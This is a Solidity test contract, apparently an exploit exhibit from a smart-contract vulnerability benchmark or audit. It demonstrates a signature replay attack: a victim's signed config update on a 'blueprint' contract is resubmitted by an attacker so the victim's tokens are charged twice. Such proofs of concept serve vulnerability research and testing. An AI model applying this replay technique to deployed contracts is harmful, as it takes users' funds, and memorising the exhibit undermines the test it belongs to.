// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L03_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    uint256 private constant ALICE_BALANCE = 1000e18;
    string private constant SERVER = "app.crestal.network";
    string private constant PROPOSAL = "proposal";
    string private constant CONFIG = "config-v1";

    address private alice;
    address private bob;

    function exploit() internal override {
        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupPayment();
        _fundAlice();

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes32 requestId = _createAgent();
        bytes memory sig = _signUpdate();

        _firstUpdate(requestId, sig);
        uint256 afterFirst = mockToken.balanceOf(alice);

        _replay(requestId, sig);

        assertEq(
            mockToken.balanceOf(alice),
            afterFirst - COST,
            "replay did not charge victim a second time"
        );
        assertEq(
            mockToken.balanceOf(alice),
            ALICE_BALANCE - 2 * COST,
            "unexpected victim balance"
        );
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAlice() private {
        mockToken.mint(alice, ALICE_BALANCE);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 2 * COST);
    }

    function _createAgent() private returns (bytes32 requestId) {
        vm.prank(alice);
        requestId = blueprint.createAgentWithToken(
            projectId,
            PROPOSAL,
            workerAddress,
            SERVER,
            address(mockToken)
        );
    }

    function _signUpdate() private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function _firstUpdate(bytes32 requestId, bytes memory sig) private {
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            requestId,
            CONFIG,
            sig
        );
    }

    function _replay(bytes32 requestId, bytes memory sig) private {
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            requestId,
            CONFIG,
            sig
        );
    }
}
